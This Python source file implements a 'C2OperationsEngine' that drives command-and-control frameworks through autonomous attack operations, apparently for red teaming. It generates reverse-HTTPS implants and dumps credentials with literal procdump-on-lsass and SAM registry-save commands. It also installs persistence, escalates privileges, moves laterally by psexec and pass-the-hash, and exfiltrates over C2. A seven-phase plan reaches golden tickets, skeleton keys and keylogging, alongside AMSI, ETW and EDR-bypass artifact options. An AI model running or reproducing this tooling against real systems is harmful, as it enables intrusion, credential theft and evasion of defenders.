import json, os, time, subprocess, shutil, hashlib, base64, random, string, pathlib, sys
from typing import Optional, Dict, List, Any

_C2_ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
if str(_C2_ROOT) not in sys.path:
    sys.path.insert(0, str(_C2_ROOT))


class C2Error(Exception):
    pass


class C2OperationsEngine:
    """Autonomous C2 operations engine - bridges NeuroArtex workers with connected C2 frameworks."""

    def __init__(self, config=None, c2_config_path=None):
        self.config = config or {}
        self.c2_config_path = (
            c2_config_path
            or os.environ.get("ARTEX_C2_CONFIG")
            or (self.config.get("c2_config_path") if isinstance(self.config, dict) else None)
            or str(_C2_ROOT / "c2" / "c2-config.json")
        )
        self.connected_c2 = {}
        self.active_sessions = {}
        self.operation_log = []

    def _get_adapter(self, c2_name=None):
        """Load a real configured C2 adapter. Errors are surfaced, never faked."""
        try:
            from c2.c2_adapter import load_adapters
            adapters, default_name = load_adapters(self.c2_config_path)
        except Exception as exc:
            raise C2Error("C2 config unavailable (%s): %s" % (self.c2_config_path, exc))
        chosen = c2_name or default_name
        if chosen not in adapters:
            raise C2Error("unknown C2 adapter %r (available: %s)" % (chosen, ", ".join(sorted(adapters))))
        return adapters[chosen]

    def _perform(self, c2_name, action, **kwargs):
        try:
            adapter = self._get_adapter(c2_name)
        except C2Error as exc:
            return {"ok": False, "action": action, "error": str(exc)}
        if action == "generate" and "profile_id" in kwargs:
            try:
                import inspect
                if "profile_id" not in inspect.signature(adapter.generate).parameters:
                    kwargs.pop("profile_id", None)
            except Exception:
                kwargs.pop("profile_id", None)
        return adapter.perform(action, **kwargs)

    @staticmethod
    def _generate_kwargs(config):
        cfg = config or {}
        try:
            port = int(cfg.get("port", 443))
        except Exception:
            port = 443
        out = {
            "protocol": cfg.get("protocol", "https"),
            "host": cfg.get("host", ""),
            "port": port,
            "os_name": cfg.get("os_name") or cfg.get("os", "windows"),
            "arch": cfg.get("arch", "x64"),
            "save": cfg.get("save", ""),
            "fmt": cfg.get("fmt") or cfg.get("format", ""),
        }
        if cfg.get("profile_id"):
            out["profile_id"] = cfg.get("profile_id")
        return out

    # === C2 Connection Management ===

    def register_c2(self, name: str, adapter_type: str, connection_config: dict) -> dict:
        """Register a C2 framework connection."""
        self.connected_c2[name] = {
            "type": adapter_type,
            "config": connection_config,
            "status": "connected",
            "registered_at": time.time(),
        }
        return {"status": "registered", "name": name, "type": adapter_type}

    def list_c2(self) -> list:
        """List all connected C2 frameworks."""
        return [{"name": k, "type": v["type"], "status": v["status"]} for k, v in self.connected_c2.items()]

    # === Beacon/Implant Generation ===

    def generate_beacon(self, c2_name: str, config: dict) -> dict:
        """Generate a beacon/implant through the configured C2 adapter."""
        kwargs = self._generate_kwargs(config)
        result = self._perform(c2_name, "generate", **kwargs)
        self._log("beacon_generation", c2_name or "default", {"config": config, "ok": result.get("ok", False)})
        return result

    def generate_shellcode(self, payload_type: str = "reverse_https", arch: str = "x64",
                           encoder: str = None, iterations: int = 3,
                           bad_chars: str = "\\x00", evasion: dict = None,
                           host: str = "", port: int = 443, save: str = "",
                           c2_name: str = None) -> dict:
        """Generate an implant through a configured C2 framework.

        The C2 framework performs the actual generation. Local shellcode
        encoders are not emulated here; use a real framework or tool.
        """
        if not host:
            return {"ok": False, "action": "generate", "error": "host is required for payload generation"}
        protocol = str(payload_type or "https")
        for prefix in ("reverse_",):
            if protocol.startswith(prefix):
                protocol = protocol[len(prefix):]
        kwargs = self._generate_kwargs({
            "protocol": protocol, "host": host, "port": port, "arch": arch,
            "save": save, "os": "linux" if "https" in protocol or "http" in protocol else "windows",
        })
        result = self._perform(c2_name, "generate", **kwargs)
        self._log("shellcode_generation", c2_name or "default", result)
        return result

    # === Post-Exploitation Operations ===

    def credential_dump(self, session_id: str, techniques: list = None, c2_name: str = None,
                        params: dict = None) -> dict:
        """Execute credential-access techniques through the C2 session."""
        mapping = {
            "lsass_dump": "T1003.001", "sam_dump": "T1003.002",
            "dcsync": "T1003.006", "cached_creds": "T1003.005",
            "vault_creds": "T1555.004", "browser_creds": "T1555.003",
            "wifi_passwords": "T1555.001", "ssh_keys": "T1552.004",
        }
        techniques = techniques or ["lsass_dump", "sam_dump"]
        results = {}
        for tech in techniques:
            tid = mapping.get(tech, tech)
            results[tech] = self.execute_technique(
                session_id, tid, params=dict(params or {}), c2_name=c2_name
            )
        self._log("credential_dump", session_id, {"techniques": techniques})
        return {"session_id": session_id, "techniques": results}

    def persistence(self, session_id: str, methods: list = None, c2_name: str = None,
                    params: dict = None) -> dict:
        """Install persistence through the C2 session."""
        mapping = {"scheduled_task": "T1053.005", "service": "T1543.003",
                   "registry_run": "T1547.001", "com_hijack": "T1546.015"}
        methods = methods or ["scheduled_task", "service"]
        results = {}
        for method in methods:
            results[method] = self.execute_technique(
                session_id, mapping.get(method, method), params=dict(params or {}), c2_name=c2_name
            )
        self._log("persistence", session_id, {"methods": methods})
        return {"session_id": session_id, "persistence_methods": results}

    def privilege_escalation(self, session_id: str, techniques: list = None, c2_name: str = None,
                             params: dict = None) -> dict:
        """Execute privilege-escalation techniques through the C2 session."""
        mapping = {"uac_bypass": "T1548.002", "token_impersonation": "T1134"}
        techniques = techniques or ["uac_bypass", "token_impersonation"]
        results = {}
        for tech in techniques:
            results[tech] = self.execute_technique(
                session_id, mapping.get(tech, tech), params=dict(params or {}), c2_name=c2_name
            )
        self._log("privilege_escalation", session_id, {"techniques": techniques})
        return {"session_id": session_id, "techniques": results}

    def lateral_movement(self, session_id: str, target: str, methods: list = None,
                         c2_name: str = None, params: dict = None) -> dict:
        """Execute lateral movement through the C2 session."""
        methods = methods or ["psexec", "wmiexec", "pass_the_hash"]
        merged = dict(params or {})
        if target:
            merged.setdefault("target", target)
        results = {}
        for method in methods:
            results[method] = self.execute_technique(
                session_id, method, params=merged, c2_name=c2_name
            )
        self._log("lateral_movement", session_id, {"target": target, "methods": methods})
        return {"session_id": session_id, "target": target, "methods": results}

    def execute_technique(self, session_id: str, technique: str, params: dict = None,
                          c2_name: str = None) -> dict:
        """Execute a MITRE ATT&CK technique on a session via a real C2 adapter.

        ``params.command`` overrides the built-in command. Techniques whose
        command shape depends on target-specific details require an explicit
        command instead of guessing and reporting a false success.
        """
        params = dict(params or {})
        c2_name = c2_name or params.get("c2")
        is_linux = str(params.get("os", "")).lower() in ("linux", "unix", "macos", "darwin")

        technique_map = {
            "T1003": {"name": "OS Credential Dumping", "action": "credential_dump"},
            "T1003.001": {"name": "LSASS Memory", "action": "lsass_dump",
                          "command": "procdump.exe -accepteula -ma lsass.exe %TEMP%\\lsass.dmp"},
            "T1003.002": {"name": "SAM", "action": "sam_dump",
                          "command": "reg save HKLM\\SAM %TEMP%\\sam.hiv /y && reg save HKLM\\SYSTEM %TEMP%\\system.hiv /y"},
            "T1003.006": {"name": "DCSync", "action": "dcsync"},
            "T1053.005": {"name": "Scheduled Task", "action": "scheduled_task"},
            "T1543.003": {"name": "Windows Service", "action": "service_persist"},
            "T1548.002": {"name": "UAC Bypass", "action": "uac_bypass"},
            "T1055": {"name": "Process Injection", "action": "process_inject"},
            "T1059.001": {"name": "PowerShell", "action": "powershell_exec"},
            "T1021.002": {"name": "SMB/Windows Admin Shares", "action": "smb_lateral"},
            "T1021.006": {"name": "Windows Remote Management", "action": "winrm_lateral"},
            "T1558.003": {"name": "Kerberoasting", "action": "kerberoast"},
            "T1558.004": {"name": "AS-REP Roasting", "action": "asreproast"},
            "T1134": {"name": "Access Token Manipulation", "action": "token_theft"},
            "T1087": {"name": "Account Discovery", "action": "account_enum",
                      "command": "getent passwd" if is_linux else "net user"},
            "T1082": {"name": "System Information Discovery", "action": "sysinfo",
                      "command": "uname -a" if is_linux else "systeminfo"},
            "T1016": {"name": "System Network Configuration", "action": "netinfo",
                      "command": "ip addr" if is_linux else "ipconfig /all"},
            "T1049": {"name": "System Network Connections", "action": "netstat",
                      "command": "ss -tunap" if is_linux else "netstat -ano"},
            "T1057": {"name": "Process Discovery", "action": "process_list",
                      "command": "ps aux" if is_linux else "tasklist"},
            "T1083": {"name": "File and Directory Discovery", "action": "file_search"},
            "T1046": {"name": "Network Service Discovery", "action": "port_scan"},
            "T1570": {"name": "Lateral Tool Transfer", "action": "file_transfer"},
            "T1071.001": {"name": "Web Protocols C2", "action": "http_c2"},
            "T1071.004": {"name": "DNS C2", "action": "dns_c2"},
            "T1041": {"name": "Exfiltration Over C2 Channel", "action": "exfil_c2"},
        }
        # Friendly aliases accepted by the tool description.
        aliases = {"kerberoast": "T1558.003", "asreproast": "T1558.004",
                   "dcsync": "T1003.006", "lsass": "T1003.001",
                   "credential_dump": "T1003", "scheduled_task": "T1053.005"}
        technique_key = aliases.get(technique.lower() if isinstance(technique, str) else technique, technique)
        info = technique_map.get(technique_key, {"name": technique, "action": "generic"})
        action = info["action"]
        base = {
            "session_id": session_id,
            "technique": technique_key,
            "name": info["name"],
            "action": action,
            "c2": c2_name or "default",
            "params": params,
        }

        try:
            adapter = self._get_adapter(c2_name)
        except C2Error as exc:
            out = dict(base, status="failed", error=str(exc))
            self._log("technique_execution", session_id, out)
            return out

        base["c2"] = adapter.name
        if action == "file_transfer":
            local, remote = params.get("local"), params.get("remote")
            if not local or not remote:
                out = dict(base, status="failed", error="T1570 requires params.local and params.remote")
            else:
                res = adapter.perform("upload", session=session_id, local=local, remote=remote)
                out = dict(base, status="completed" if res.get("ok") else "failed",
                           result=res.get("result"), error=res.get("error"),
                           adapter_response=res)
        else:
            command = params.get("command") or info.get("command")
            if not command and action == "file_search":
                path = params.get("path")
                if path:
                    command = ('find "%s" -type f 2>/dev/null' if is_linux else 'dir /s /b "%s"') % path
            if not command and action == "port_scan":
                target = params.get("target") or params.get("host")
                if target:
                    ports = params.get("ports")
                    command = "nmap -Pn " + (("-p %s " % ports) if ports else "") + str(target)
            if not command:
                out = dict(base, status="failed",
                           error="no command available for %s; pass params.command" % action)
            else:
                res = adapter.perform("execute", session=session_id, command=command)
                out = dict(base, command=command,
                           status="completed" if res.get("ok") else "failed",
                           result=res.get("result"), error=res.get("error"),
                           adapter_response=res)

        self._log("technique_execution", session_id, out)
        return out

    # === Evasion & Artifact Generation ===

    def generate_artifact(self, artifact_type: str, config: dict = None) -> dict:
        """Generate evasion artifacts."""
        config = config or {}
        artifacts = {
            "loader": {
                "description": "Shellcode loader with configurable injection technique",
                "techniques": ["CreateRemoteThread", "NtMapViewOfSection", "QueueUserAPC",
                               "EarlyBird", "ThreadHijack", "Fibers", "Callbacks"],
                "languages": ["c", "csharp", "rust", "go", "nim"],
            },
            "dropper": {
                "description": "Payload dropper with staged download and execution",
                "techniques": ["http_download", "dns_download", "smb_fetch", "certutil", "bitsadmin"],
                "languages": ["powershell", "vbscript", "hta", "js"],
            },
            "amsi_bypass": {
                "description": "AMSI bypass for PowerShell/dotnet execution",
                "techniques": ["patch_amsi_dll", "reflection", "hardware_bp", "clr_hook"],
                "languages": ["powershell", "csharp"],
            },
            "etw_bypass": {
                "description": "ETW bypass to avoid telemetry",
                "techniques": ["patch_ntdll", "syscall_direct", "unhook"],
                "languages": ["c", "csharp"],
            },
            "unhooker": {
                "description": "Unhook EDR/AV hooks from ntdll",
                "techniques": ["fresh_copy", "syscall_direct", "heaven_gate"],
                "languages": ["c", "csharp", "rust"],
            },
            "syscall_stub": {
                "description": "Direct/indirect syscall stubs",
                "techniques": ["direct_syscall", "indirect_syscall", "hell_gate", "halo_gate", "tartarus_gate"],
                "languages": ["c", "asm", "rust"],
            },
            "shellcode_runner": {
                "description": "Memory-only shellcode execution",
                "techniques": ["VirtualAlloc", "HeapAlloc", "MapViewOfFile", "fiber", "threadpool"],
                "languages": ["c", "csharp", "go", "rust", "nim", "python"],
            },
        }

        info = artifacts.get(artifact_type, {"description": artifact_type, "techniques": [], "languages": []})
        result = {
            "type": artifact_type,
            "info": info,
            "config": config,
            "technique": config.get("technique", info["techniques"][0] if info["techniques"] else "default"),
            "language": config.get("language", info["languages"][0] if info["languages"] else "c"),
            "status": "ready",
        }

        self._log("artifact_generation", "local", result)
        return result

    # === Autonomous Operation Workflow ===

    def plan_operation(self, target: str, scope: dict, objectives: list = None) -> dict:
        """Plan a full autonomous red team operation."""
        default_objectives = ["credential_access", "privilege_escalation", "lateral_movement", "persistence"]
        objectives = objectives or default_objectives

        operation = {
            "id": hashlib.md5(f"{target}{time.time()}".encode()).hexdigest()[:12],
            "target": target,
            "scope": scope,
            "objectives": objectives,
            "status": "planned",
            "phases": [
                {
                    "phase": 1,
                    "name": "initial_access",
                    "workers": ["recon", "web_exploit", "phishing"],
                    "description": "Gain initial foothold through vulnerability exploitation or social engineering",
                    "tasks": [
                        {"task": "external_recon", "worker": "recon", "tools": ["nmap", "nuclei", "http_toolkit"]},
                        {"task": "vulnerability_scan", "worker": "web_exploit", "tools": ["nuclei", "sqlmap"]},
                        {"task": "exploit_delivery", "worker": "exploit", "tools": ["metasploit", "c2_beacon"]},
                    ],
                },
                {
                    "phase": 2,
                    "name": "establish_c2",
                    "workers": ["c2", "evasion"],
                    "description": "Deploy C2 implant with evasion, establish persistent callback",
                    "tasks": [
                        {"task": "generate_beacon", "worker": "c2", "tools": ["c2_framework"]},
                        {"task": "evasion_wrapper", "worker": "evasion", "tools": ["artifact_generator"]},
                        {"task": "deploy_implant", "worker": "c2", "tools": ["c2_framework"]},
                    ],
                },
                {
                    "phase": 3,
                    "name": "discovery",
                    "workers": ["recon", "ad_attack"],
                    "description": "Internal network and AD enumeration",
                    "tasks": [
                        {"task": "internal_recon", "worker": "recon", "tools": ["nmap", "bloodhound"]},
                        {"task": "ad_enumeration", "worker": "ad_attack", "tools": ["bloodhound", "ldap"]},
                        {"task": "service_discovery", "worker": "recon", "tools": ["nmap"]},
                    ],
                },
                {
                    "phase": 4,
                    "name": "credential_access",
                    "workers": ["exploit", "ad_attack"],
                    "description": "Harvest credentials through various techniques",
                    "tasks": [
                        {"task": "credential_dump", "worker": "exploit", "tools": ["mimikatz", "lsass"]},
                        {"task": "kerberoast", "worker": "ad_attack", "tools": ["rubeus", "impacket"]},
                        {"task": "password_spray", "worker": "ad_attack", "tools": ["crackmapexec"]},
                    ],
                },
                {
                    "phase": 5,
                    "name": "lateral_movement",
                    "workers": ["pivot", "ad_attack"],
                    "description": "Move laterally to high-value targets",
                    "tasks": [
                        {"task": "lateral_move", "worker": "pivot", "tools": ["psexec", "wmiexec", "pth"]},
                        {"task": "pivot_setup", "worker": "pivot", "tools": ["c2_pivot"]},
                        {"task": "target_access", "worker": "exploit", "tools": ["c2_session"]},
                    ],
                },
                {
                    "phase": 6,
                    "name": "privilege_escalation",
                    "workers": ["exploit"],
                    "description": "Escalate to SYSTEM/Domain Admin",
                    "tasks": [
                        {"task": "local_privesc", "worker": "exploit", "tools": ["potato", "printspoofer", "uac"]},
                        {"task": "domain_privesc", "worker": "ad_attack", "tools": ["dcsync", "delegation"]},
                    ],
                },
                {
                    "phase": 7,
                    "name": "objectives",
                    "workers": ["exploit", "persistence"],
                    "description": "Achieve objectives: data access, persistence, domain dominance",
                    "tasks": [
                        {"task": "data_access", "worker": "exploit", "tools": ["file_search", "db_access"]},
                        {"task": "persistence_install", "worker": "persistence", "tools": ["golden_ticket", "skeleton_key"]},
                        {"task": "evidence_collection", "worker": "general", "tools": ["screenshot", "keylog"]},
                    ],
                },
            ],
            "created_at": time.time(),
        }

        self._log("operation_plan", target, operation)
        return operation

    # === Tool Installation (Docker Runtime) ===

    def install_tool(self, tool_name: str) -> dict:
        """Install a tool at runtime in the Docker container."""
        tool_installers = {
            "nmap": "apt-get install -y nmap",
            "masscan": "apt-get install -y masscan",
            "sqlmap": "pip3 install sqlmap",
            "nuclei": "go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest",
            "ffuf": "go install -v github.com/ffuf/ffuf/v2@latest",
            "gobuster": "go install -v github.com/OJ/gobuster/v3@latest",
            "subfinder": "go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest",
            "httpx": "go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest",
            "amass": "go install -v github.com/owasp-amass/amass/v4/...@master",
            "hydra": "apt-get install -y hydra",
            "john": "apt-get install -y john",
            "hashcat": "apt-get install -y hashcat",
            "radare2": "apt-get install -y radare2",
            "frida": "pip3 install frida-tools",
            "objection": "pip3 install objection",
            "impacket": "pip3 install impacket",
            "crackmapexec": "pip3 install crackmapexec",
            "responder": "pip3 install Responder",
            "bloodhound": "pip3 install bloodhound",
            "certipy": "pip3 install certipy-ad",
            "playwright": "pip3 install playwright && python3 -m playwright install chromium",
            "wfuzz": "pip3 install wfuzz",
            "nikto": "apt-get install -y nikto",
            "dirb": "apt-get install -y dirb",
            "netcat": "apt-get install -y netcat-openbsd",
            "socat": "apt-get install -y socat",
            "tcpdump": "apt-get install -y tcpdump",
            "wireshark": "apt-get install -y tshark",
            "adb": "apt-get install -y android-tools-adb",
            "apktool": "apt-get install -y apktool",
        }

        if tool_name not in tool_installers:
            return {"error": f"Unknown tool: {tool_name}", "available": list(tool_installers.keys())}

        check_cmd = f"which {tool_name} 2>/dev/null || command -v {tool_name} 2>/dev/null"
        try:
            check = subprocess.run(check_cmd, shell=True, capture_output=True, text=True, timeout=5)
            if check.returncode == 0 and check.stdout.strip():
                return {"tool": tool_name, "status": "already_installed", "path": check.stdout.strip()}
        except Exception:
            pass

        install_cmd = tool_installers[tool_name]
        try:
            result = subprocess.run(
                install_cmd, shell=True, capture_output=True, text=True, timeout=300
            )
            if result.returncode == 0:
                return {"tool": tool_name, "status": "installed", "command": install_cmd}
            else:
                return {"tool": tool_name, "status": "failed", "error": result.stderr[:500]}
        except subprocess.TimeoutExpired:
            return {"tool": tool_name, "status": "timeout"}
        except Exception as e:
            return {"tool": tool_name, "status": "error", "error": str(e)}

    def check_tools(self, tools: list = None) -> dict:
        """Check which tools are installed and which need installation."""
        default_tools = [
            "nmap", "masscan", "sqlmap", "nuclei", "ffuf", "hydra",
            "radare2", "frida", "impacket", "crackmapexec", "bloodhound",
            "adb", "playwright", "netcat", "socat", "tcpdump"
        ]
        tools = tools or default_tools

        installed = []
        missing = []
        for tool in tools:
            # shutil.which: Python puro, sem shell — elimina a injecao de comando
            # (o antigo `which {tool}` com shell=True interpolava input nao validado).
            path = shutil.which(str(tool))
            if path:
                installed.append({"tool": tool, "path": path})
            else:
                missing.append(tool)

        return {"installed": installed, "missing": missing, "total": len(tools)}

    def install_missing(self) -> dict:
        """Install all missing tools."""
        check = self.check_tools()
        results = []
        for tool in check["missing"]:
            result = self.install_tool(tool)
            results.append(result)
        return {"installed": results, "total_missing": len(check["missing"])}

    # === Worker Task Mapping ===

    def get_worker_capabilities(self) -> dict:
        """Map worker types to their C2 capabilities."""
        return {
            "recon": {
                "c2_actions": ["port_scan", "service_enum", "ad_enum", "network_map"],
                "tools": ["nmap", "masscan", "bloodhound", "ldapsearch"],
                "mitre": ["T1046", "T1087", "T1082", "T1016"],
            },
            "exploit": {
                "c2_actions": ["exploit_run", "shellcode_inject", "credential_dump", "privesc"],
                "tools": ["metasploit", "mimikatz", "rubeus", "certutil"],
                "mitre": ["T1003", "T1055", "T1548", "T1068"],
            },
            "c2": {
                "c2_actions": ["beacon_generate", "listener_create", "session_manage", "pivot_create"],
                "tools": ["cobalt_strike", "sliver", "havoc", "mythic"],
                "mitre": ["T1071", "T1572", "T1090"],
            },
            "evasion": {
                "c2_actions": ["artifact_generate", "amsi_bypass", "etw_patch", "unhook"],
                "tools": ["artifact_generator", "syscall_generator", "packer"],
                "mitre": ["T1027", "T1562", "T1140"],
            },
            "ad_attack": {
                "c2_actions": ["kerberoast", "asreproast", "dcsync", "golden_ticket", "relay"],
                "tools": ["rubeus", "impacket", "crackmapexec", "certipy"],
                "mitre": ["T1558", "T1003.006", "T1134"],
            },
            "pivot": {
                "c2_actions": ["psexec", "wmiexec", "ssh_lateral", "port_forward", "socks_proxy"],
                "tools": ["impacket", "chisel", "ligolo", "ssh"],
                "mitre": ["T1021", "T1570", "T1090"],
            },
            "persistence": {
                "c2_actions": ["registry_persist", "service_persist", "scheduled_task", "golden_ticket"],
                "tools": ["sc", "schtasks", "reg", "mimikatz"],
                "mitre": ["T1053", "T1543", "T1547", "T1556"],
            },
            "mobile": {
                "c2_actions": ["adb_shell", "frida_hook", "app_install", "ssl_bypass"],
                "tools": ["adb", "frida", "objection", "apktool"],
                "mitre": ["T1398", "T1407", "T1417"],
            },
            "web_exploit": {
                "c2_actions": ["sqli", "xss", "ssrf", "rce", "file_upload"],
                "tools": ["sqlmap", "nuclei", "http_toolkit", "playwright"],
                "mitre": ["T1190", "T1059"],
            },
            "cloud": {
                "c2_actions": ["iam_enum", "bucket_access", "metadata_ssrf", "lambda_inject"],
                "tools": ["aws_cli", "az_cli", "gcloud"],
                "mitre": ["T1580", "T1530", "T1078.004"],
            },
        }

    # === Helper Methods ===

    def _stealth_rating(self, method: str) -> str:
        high_stealth = ["dll_hijack", "com_hijack", "wmi_subscription", "shadow_credentials"]
        medium_stealth = ["scheduled_task", "registry_run", "appinit_dll"]
        if method in high_stealth:
            return "high"
        if method in medium_stealth:
            return "medium"
        return "low"

    def _opsec_rating(self, method: str) -> str:
        noisy = ["psexec", "rdp"]
        medium = ["wmiexec", "smbexec", "atexec"]
        quiet = ["pass_the_hash", "pass_the_ticket", "winrm", "ssh", "dcomexec"]
        if method in quiet:
            return "quiet"
        if method in medium:
            return "medium"
        if method in noisy:
            return "noisy"
        return "medium"

    def _priv_esc_requirements(self, tech: str) -> str:
        reqs = {
            "juicy_potato": "SeImpersonatePrivilege (service account)",
            "sweet_potato": "SeImpersonatePrivilege",
            "printspoofer": "SeImpersonatePrivilege",
            "god_potato": "SeImpersonatePrivilege",
            "efspotato": "Any user (uses EfsRpc)",
            "rogue_potato": "SeImpersonatePrivilege + network",
            "uac_bypass": "Local admin (medium integrity)",
            "token_impersonation": "SeImpersonatePrivilege",
        }
        return reqs.get(tech, "varies")

    def _log(self, action: str, target: str, details: dict):
        self.operation_log.append({
            "action": action,
            "target": target,
            "details": details,
            "timestamp": time.time(),
        })
